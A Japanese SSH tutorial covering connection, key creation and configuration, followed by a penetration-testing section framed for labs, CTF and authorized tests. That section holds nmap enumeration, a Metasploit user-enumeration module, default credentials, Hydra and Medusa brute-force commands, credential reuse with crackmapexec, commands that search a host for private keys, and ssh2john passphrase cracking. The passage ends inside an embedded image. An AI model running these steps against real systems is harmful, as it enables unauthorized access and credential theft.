---
title: SSHとは？接続方法・鍵作成・ポート22への攻撃と防御
description: SSHとは何か、Linux・macOS・Windowsでの接続方法と鍵の作り方、トンネルを解説。ポート22への総当たりや秘密鍵の盗用といった攻撃と、その防御策も紹介します。
image: /ssh.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - openssh
  - ssh-tunneling
featured: true
slug: ssh
keyword: ssh
ai_label: translated
---
**SSHは、暗号化された接続でリモートのコンピューターを操作するためのプロトコルで、通常はTCPのポート22を使います。** ここでは、Linux、macOS、Windowsでの使い方に加えて、検証環境、CTF、許可を得たテストでの攻撃手法と、それを止める設定を紹介します。

## SSHとは何ですか？仕組みと役割

**SSH接続とは、別のマシンのターミナルを目の前にあるかのように操作する仕組みです。** SSHは**Secure Shell**の略で、「安全なシェル」という意味です。以前はTelnetが使われていましたが、Telnetはパスワードを含むすべての通信を平文で送るため、置き換えられました。今では、ファイルのコピー、GitHubへのコード公開、ほかのサービスを暗号化された経路に通す用途にも使われています。

接続先では、`sshd`というプログラムが待ち受けています。通常はTCPのポート22です。接続のたびに、次の順番で同じことが行われます。

![SSH接続の仕組み：まず暗号化された通信路を作り、次に本人確認を行う](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDUzOSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDvoh6rliIbjga5QQyB8IFNTSOOCteODvOODkOODvCZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCDjg53jg7zjg4gyMuOBp+aOpee2muOCkumWi+WniyZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCDjg5Djg7zjgrjjg6fjg7PjgpLlubPmlofjgafpgJrnn6UmcXVvdDssICZxdW90OzIgJmd0OyAxIHwg5YWs6ZaL6Y2144KS5o+Q56S6JnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IOmNteOCkuWQiOaEj+OBl+OAgemAmuS/oeOCkuaal+WPt+WMliZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCDjg5Hjgrnjg6/jg7zjg4njgb7jgZ/jga/pjbXjgafmnKzkurrnorroqo0mcXVvdDssICZxdW90OzIgJmd0OyAxIHwg44K/44O844Of44OK44Or44KS6ZaL44GPJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjUzOSIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjUyNyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjUyNyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjE1OS4zNzQiIHk9Ijg5IiB3aWR0aD0iMjQxLjI1MyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4g44Od44O844OIMjLjgafmjqXntprjgpLplovlp4s8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjEzOCIgeDI9IjQxMCIgeTI9IjEzOCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTUwLjg5OSIgeT0iMTYyIiB3aWR0aD0iMjU4LjIwMiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4g44OQ44O844K444On44Oz44KS5bmz5paH44Gn6YCa55+lPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIyMTEiIHgyPSIxNTAiIHkyPSIyMTEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE5OS4wNDkiIHk9IjIzNSIgd2lkdGg9IjE2MS45MDIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIOWFrOmWi+mNteOCkuaPkOekujwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjg0IiB4Mj0iMTUwIiB5Mj0iMjg0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNDEuMjY5IiB5PSIzMDgiIHdpZHRoPSIyNzcuNDYyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzMwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiDpjbXjgpLlkIjmhI/jgZfjgIHpgJrkv6HjgpLmmpflj7fljJY8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjM1NyIgeDI9IjQxMCIgeTI9IjM1NyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTIyLjAwOSIgeT0iMzgxIiB3aWR0aD0iMzE1Ljk4MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjQwMyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NS4g44OR44K544Ov44O844OJ44G+44Gf44Gv6Y2144Gn5pys5Lq656K66KqNPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSI0MzAiIHgyPSI0MTAiIHkyPSI0MzAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE3OS43ODkiIHk9IjQ1NCIgd2lkdGg9IjIwMC40MjIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI0NzYiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjYuIOOCv+ODvOODn+ODiuODq+OCkumWi+OBjzwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iNTAzIiB4Mj0iMTUwIiB5Mj0iNTAzIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjE0NiIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+6Ieq5YiG44GuUEM8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5TU0jjgrXjg7zjg5Djg7w8L3RleHQ+Cjwvc3ZnPgo=)

攻撃者にとって重要なのは2つの段階です。バージョン情報は暗号化の前に送られるため、誰でも読めます。また、パスワードが弱い場合や、鍵が間違った人の手に渡った場合は、暗号化があっても意味がありません。以下で扱う攻撃のほとんどは、この2つのどちらかを突いたものです。

### SSHとSSLの違いは何ですか？

SSHはターミナルを、TLSはWebサイトやアプリの通信を守る仕組みです。一緒に語られることが多いですが、役割は違います。

| 名前 | 用途 | SSHとの違い |
| --- | --- | --- |
| Telnet | リモートのターミナル、ポート23 | すべてを平文で送ります。見つかったら無効にしてください |
| SFTP | ファイルのコピー | SSHの中を通ります。同じポートと同じ認証情報を使います |
| TLS（旧SSL）とHTTPS | Webサイトやアプリの暗号化、通常はポート443 | プログラムの通信を守るもので、ターミナルは提供しません |
| VPN | 端末をネットワーク全体に接続 | SSHは1台のマシン、またはトンネルを通した1つのポートにつなぎます |
| RDP | Windowsのリモートデスクトップ、ポート3389 | 画面を表示しますが、SSHはテキストだけです |

## SSH接続はどうやるのですか？Linux、macOS、Windowsの場合

コマンドはどのOSでも同じです。ターミナルを開いてください（Windowsではコマンドプロンプトか PowerShellで構いません）。「ユーザー名@アドレス」の形式で入力します:

```bash
ssh user@server

# 別のポートで待ち受けるサーバー
ssh -p 2222 user@server

# コマンドを1つだけ実行して終了
ssh user@server id
```

初回は、クライアントがサーバーを知らないと表示し、フィンガープリント（マシンの鍵を識別するコード）を示します。サーバー管理者から伝えられた値と比べ、問題がなければ`yes`と入力します。後日`REMOTE HOST IDENTIFICATION HAS CHANGED`が表示された場合は鍵が変わっています。サーバーを再インストールしたか、誰かが間に入っている可能性があります。古い鍵を`ssh-keygen -R <host>`で消す前に、必ず確認してください。

### UbuntuでSSHサーバーを有効にする

Ubuntuのマシンに入るには、そのマシンでサーバーが動いている必要があります:

```bash
sudo apt install openssh-server

# 再起動の前に設定を確認
sudo sshd -t
sudo systemctl restart ssh.service
```

`sshd -t`で設定を確認します。何も表示されなければ、設定は正しく書けています。再起動の前に必ず実行してください。設定に誤りがあるとサーバーが起動しなくなる場合があり、SSHが唯一の接続手段だと、そのまま締め出されてしまいます。設定は`/etc/ssh/sshd_config`と、`/etc/ssh/sshd_config.d/`の中にあるファイルに書かれています。

### WindowsでSSHサーバーを有効にする

WindowsにはすでにOpenSSHのクライアントとサーバーが含まれています。Windows Server 2025ではサーバーがインストール済みで、起動するだけです。それ以外のバージョンでは、先に**OpenSSH Server**の機能を追加してください。管理者としてPowerShellを開き、次を実行します:

```powershell
Start-Service sshd
Set-Service -Name sshd -StartupType 'Automatic'
```

2行目は、起動のたびにサービスが自動で立ち上がるようにします。SSHを使わずにWindowsを管理する方法としては、ポート5985のWinRMもあります。

## SSH鍵を作る：ssh-keygenの使い方

SSHの鍵は2つのファイルの組み合わせです。**秘密鍵**は自分のコンピューターに残し、**公開鍵**（`.pub`ファイルの中身）をサーバーにコピーします。通常、秘密鍵を持っている人は、アカウントのパスワードを知らなくてもログインできます。

```bash
# 鍵ペアを作成
ssh-keygen -t ed25519

# 公開鍵をサーバーにコピー
ssh-copy-id user@server
```

`ed25519`を選びましょう。短く、速く処理できます。RSA 4096ビットは、ed25519を知らない古いシステムでのみ必要です。`ssh-keygen`がパスフレーズ（ファイルを保護するパスワード）を尋ねてきたら、必ず設定してください。ファイルが盗まれても、持ち出した人はパスフレーズを推測しなければなりません。`ssh-copy-id`は、サーバーの`~/.ssh/authorized_keys`に公開鍵を追加します。このファイルには、ログインを許可する鍵の一覧が入っています。

GitHubでも同じ鍵ペアを使えます。`id_ed25519.pub`の内容をアカウントの設定に貼り付けてから、次を実行してください:

```bash
ssh -T git@github.com
```

ユーザー名で挨拶されれば、接続は成功です。シェルは提供されないと表示されますが、これは正常な動作です。

### WindowsでのSSH鍵：ssh-keygen、PuTTY、PuTTYgen

Windowsでは、PowerShellを使うのが最も手軽です。`ssh-keygen`はすでに入っています。足りないのは`ssh-copy-id`だけなので、公開鍵は次のようにコピーします:

```powershell
ssh-keygen -t ed25519
type $env:USERPROFILE\.ssh\id_ed25519.pub | ssh user@server "cat >> .ssh/authorized_keys"
```

サーバーがWindowsで、ユーザーが管理者の場合は、鍵を`C:\ProgramData\ssh\administrators_authorized_keys`に入れる必要があります。「鍵は正しいのに接続できない」原因としてよくあるものです。

**PuTTY**はGUIのSSHクライアントです。**PuTTYgen**は独自の形式で鍵を作るツールで、拡張子は`.ppk`です。OpenSSHはこの形式を読めないため、変換が必要になることもあります。PuTTYgenでファイルを読み込み、**Conversions**メニューからOpenSSH形式で書き出してください。Linuxではコマンド1つで済みます:

```bash
# PuTTYからOpenSSHへ
puttygen key.ppk -O private-openssh -o id_key

# OpenSSHからPuTTYへ
puttygen id_key -o key.ppk
```

テストでも重要です。共有フォルダで見つかった`.ppk`というファイルは、ほかの秘密鍵と同じように扱います。

### SSH configファイルで接続設定をまとめる

サーバーが多い場合は、`~/.ssh/config`ファイルを使うと便利です。次の設定を書いておけば、`ssh web`と入力するだけで接続できます:

```text
Host web
    HostName 10.10.10.10
    User admin
    Port 2222
    IdentityFile ~/.ssh/id_ed25519
```

許可を得たテストでは、侵害したマシンでまず読むべきファイルの1つです。ユーザーがどこに接続でき、どの鍵を使うかが分かります。

### GitHubとGitLab用のSSH鍵

SSH鍵があれば、毎回パスワードを入力せずにコードを取得・送信できます。鍵ペアを作成し、エージェント（開いている鍵を記憶するプログラム）に登録してから、公開鍵を表示します:

```bash
ssh-keygen -t ed25519 -C "you@example.com"

eval "$(ssh-agent -s)"
ssh-add ~/.ssh/id_ed25519

cat ~/.ssh/id_ed25519.pub
```

1行すべてをコピーして、アカウントに貼り付けてください:

- **GitHub**：プロフィール画像、**Settings**、**SSH and GPG keys**、**New SSH key**の順に選択します。
- **GitLab**：アバター、**Edit profile**、**Access**、**SSH keys**、**Add new key**の順に選択します。

次に接続を確認します:

```bash
ssh -T git@github.com
ssh -T git@gitlab.com
```

利用しているネットワークでポート22が遮断されている場合、GitHubはポート443でも応答します。次の行を`~/.ssh/config`に追加してください:

```text
Host github.com
    Hostname ssh.github.com
    Port 443
    User git
```

ペネトレーションテストでは、逆の見方をします。サーバーで見つけた鍵で、企業のリポジトリを開けてしまうことがあります。その鍵で`ssh -T`を実行すると、何もダウンロードしなくても、どのアカウントに属する鍵かが分かります。

## 列挙：ポート22から分かること

列挙（攻撃の前に情報を集めること）は、サーバーが名乗るバナーの確認から始まります。このページの`127.0.0.1`の実行例は、社内の検証サーバーから取得したものです。Ubuntu上のOpenSSH 9.6p1で、ポート2222で待ち受けています。

```bash
nc -vn 127.0.0.1 2222
```

```text
SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20
```

ここでは、ソフトウェア、バージョン、システムが分かります。末尾の部分に注意してください。UbuntuやDebianは、OpenSSHの番号を変えずに脆弱性を修正します。「9.6p1」でも修正済みの場合があるため、レポートに「脆弱」と書く前に、パッケージの完全なバージョンをディストリビューションの注意情報と照合してください。

次に、サーバーが受け付ける設定を問い合わせます。同じ確認は[Nmap](/ja/articles/nmap/)やssh-auditでも行えます:

```bash
# サーバーのバージョンと鍵
nmap -sV -sC -p 22 <IP>

# SSHは別のポートに隠れていますか？
nmap -p- --open <IP>

# ユーザーの認証方法
nmap -p 22 --script ssh-auth-methods --script-args="ssh.user=root" <IP>

# アルゴリズム：まずは単純な一覧、次に評価付きの一覧
nmap -p 22 --script ssh2-enum-algos <IP>
ssh-audit <IP>

# サーバーの公開鍵
ssh-keyscan -t ed25519 <IP>
```

次の手順を決めるのは、`ssh-auth-methods`の応答です:

```text
| ssh-auth-methods:
|   Supported authentication methods:
|     publickey
|     password
|_    keyboard-interactive
```

- **`password`がある**：認証情報を試す価値があります。
- **`publickey`しかない**：総当たりは意味がないため、鍵を探す必要があります。
- **`keyboard-interactive`がある**：通常のパスワードか二要素認証のどちらかです。実際に試すと分かります。

`ssh-keyscan`が2つのアドレスで同じ鍵を返した場合は、同じマシンか、同じディスクの2つのコピーを見ていることになります。`ssh-audit`が指摘する古いアルゴリズムはレポートに記載しますが、それだけで侵入できるわけではありません。

### 有効なユーザーを調べる（CVE-2018-15473）

バージョン7.7までのOpenSSHは、ユーザーが存在する場合、不正な要求に対する応答が異なります。ユーザー名の一覧を使えば、パスワードを知らなくても実在するユーザーを特定できます。Metasploitにはそのためのモジュールが用意されています:

```text
msfconsole -q
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS 10.10.10.10
set USER_FILE /usr/share/metasploit-framework/data/wordlists/unix_users.txt
run
```

先に一覧に架空の名前を入れてください。そのモジュールが架空の名前も存在すると判定した場合、結果は信頼できません。修正済みのバージョンでは、ユーザー名をほかの場所から探します。Webサイト、メール、ドキュメントのメタデータなどです。

## 初期設定の認証情報とパスワードの総当たり

`password`を受け付けるサーバーが必要です。総当たり（パスワードを1つずつ試すこと）の前に、出荷時の初期認証情報を試してください。数回の試行で済み、失敗の記録もほとんど残りません。

| システム | ユーザー | パスワード |
| --- | --- | --- |
| Raspberry Pi（古いイメージ） | `pi` | `raspberry` |
| Cisco | `cisco` | `cisco` |
| Linuxの検証用マシン | `root` | `root`、`toor` |

うまくいかない場合は、リストを使う方法に進みます。Hydraが一般的で、Medusaも同じ作業ができます:

```bash
# 1人のユーザー、多数のパスワード
hydra -l admin -P passwords.txt -t 4 ssh://<IP>

# Medusaで同じ作業
medusa -h <IP> -u admin -P passwords.txt -M ssh -t 4

# 代替案
ncrack -p 22 --user root -P passwords.txt <IP>
legba ssh --username admin --password passwords.txt --target <IP>:22
```

検証環境に対して、3つのパスワードのリストを使うと、Hydraは次のように応答します:

```text
[2222][ssh] host: 127.0.0.1   login: lab   password: sunshine
1 of 1 target successfully completed, 1 valid password found
```

`-t 4`の範囲に留めてください。同時に多くの試行を行うと、多くのサーバーが接続を切ります。その結果、正しいパスワードを見逃すことがあります。1つのパスワードを多数のユーザーに試す場合（`-L users.txt -p`）はパスワードスプレーと呼ばれ、個々のアカウントのロックを避けやすい方法です。

最近のOpenSSHには、**PerSourcePenalties**という自動の抑制機能もあります。失敗を繰り返したアドレスを、しばらく拒否します。設定は不要です。当社の検証環境の9.6にはまだ入っていません。サーバーが自分だけ応答しなくなった場合は、この機能か、fail2banが原因であることがよくあります。

### 同じパスワードを他のマシンで試す

見つけた認証情報は、テストの対象に含まれる他のネットワーク機器でも試してください。管理者は同じ認証情報を使い回すことがよくあるためです。

```bash
crackmapexec ssh <SUBNET> -u admin -p <PASSWORD> --continue-on-success
```

`[+]`の印は、接続できた場所を示します。CrackMapExecは開発が終了しており、後継はNetExecです。コマンドは`netexec`で始まります。古いUnixのマシンは、パスワードなしでお互いを信頼している場合があり、その場合はポート513のrloginで接続できることがあります。

## 盗まれた秘密鍵：探す、開く、使う

サーバーが鍵だけを受け付ける場合は、鍵を探します。鍵は個人用フォルダ、バックアップ、Gitリポジトリ、公開された共有フォルダなどにあります。たとえば匿名アクセスのFTPなどです。すでにそのマシンでシェルを持っている場合は、次のようにします:

```bash
find / -name authorized_keys 2>/dev/null
find / -name "id_*" 2>/dev/null

# 秘密鍵を含む任意の名前のファイル
grep -lr "PRIVATE KEY" /home /root /opt /var 2>/dev/null
```

SSH-KeyHunterを使うと、この探索を自動化できます。鍵を手に入れたら、パスフレーズで保護されているかを確認し、次のように使います:

```bash
chmod 600 id_rsa

# パスフレーズがない場合のみ公開鍵を表示
ssh-keygen -y -P '' -f id_rsa

ssh -i id_rsa user@server
```

秘密鍵にパスフレーズがなければ、`ssh-keygen -y`は公開鍵を表示します。パスフレーズがある場合は`incorrect passphrase supplied`と応答します。公開鍵の末尾には、名前やマシン名が書かれたコメントがあることが多く、試すべきユーザー名を判断する手がかりになります。`chmod 600`がないと、ほかのユーザーが読めてしまうため、クライアントはその鍵を無視します:

```text
Permissions 0644 for 'id_lab' are too open.
This private key will be ignored.
```

パスフレーズがある場合は、サーバーに触れずに、手元のコンピューターで推測を試します:

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

`ssh2john`は鍵をハッシュ（パスワードを推測で逆算するしかない指紋のようなもの）に変換し、Johnがその値を一覧と照合します。パスフレーズが長くランダムであれば、推測し切ることはできません。なお、この作業はサーバーのログに残りません。

### 鍵からrootまで：一連の流れ

CTFでは、ポート22はたいてい最初ではなく2番目のステップです:

![CTFでよくある流れ：鍵は別の場所にあり、SSHで扉を開け、sudoでrootになる](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDYyMyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90OyEg5Yy/5ZCNRlRQIHwg44OQ44OD44Kv44Ki44OD44OX44Gr56eY5a+G6Y2144GM44GC44KLJnF1b3Q7LCAmcXVvdDshIOODkeOCueODleODrOODvOOCuiB8IEpvaG7jgYzljZjoqp7jg6rjgrnjg4jjgafopovjgaTjgZHjgosmcXVvdDssICZxdW90OyEgU1NI44Ki44Kv44K744K5IHwg6Y2144Gn5LiA6Iis44Om44O844K244O844Gu44K744OD44K344On44Oz44GM6ZaL44GPJnF1b3Q7LCAmcXVvdDshIHN1ZG/jga7oqK3lrprjg5/jgrkgfCDnhKHlrrPjgarjg5fjg63jgrDjg6njg6DjgYxyb29044Gn5YuV5L2cJnF1b3Q7LCAmcXVvdDshIFJvb3QgfCDjgZ3jga7jg5fjg63jgrDjg6njg6DjgYzjgrfjgqfjg6vjgpLplovjgY8mcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNjIzIiBmaWxsPSIjNmIwMDAxIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI0IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjYyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiDljL/lkI1GVFA8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI4OCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+44OQ44OD44Kv44Ki44OD44OX44Gr56eY5a+G6Y2144GM44GC44KLPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDciIHgyPSIyODAiIHkyPSIxNDUiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSIxNDciIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4yLiDjg5Hjgrnjg5Xjg6zjg7zjgro8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSIyMTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPkpvaG7jgYzljZjoqp7jg6rjgrnjg4jjgafopovjgaTjgZHjgos8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjIzMCIgeDI9IjI4MCIgeTI9IjI2OCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI3MCIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMDgiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPjMuIFNTSOOCouOCr+OCu+OCuTwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjMzNCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+6Y2144Gn5LiA6Iis44Om44O844K244O844Gu44K744OD44K344On44Oz44GM6ZaL44GPPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIzNTMiIHgyPSIyODAiIHkyPSIzOTEiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSIzOTMiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNDMxIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj40LiBzdWRv44Gu6Kit5a6a44Of44K5PC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iNDU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj7nhKHlrrPjgarjg5fjg63jgrDjg6njg6DjgYxyb29044Gn5YuV5L2cPC90ZXh0PgogIDxsaW5lIHgxPSIyOD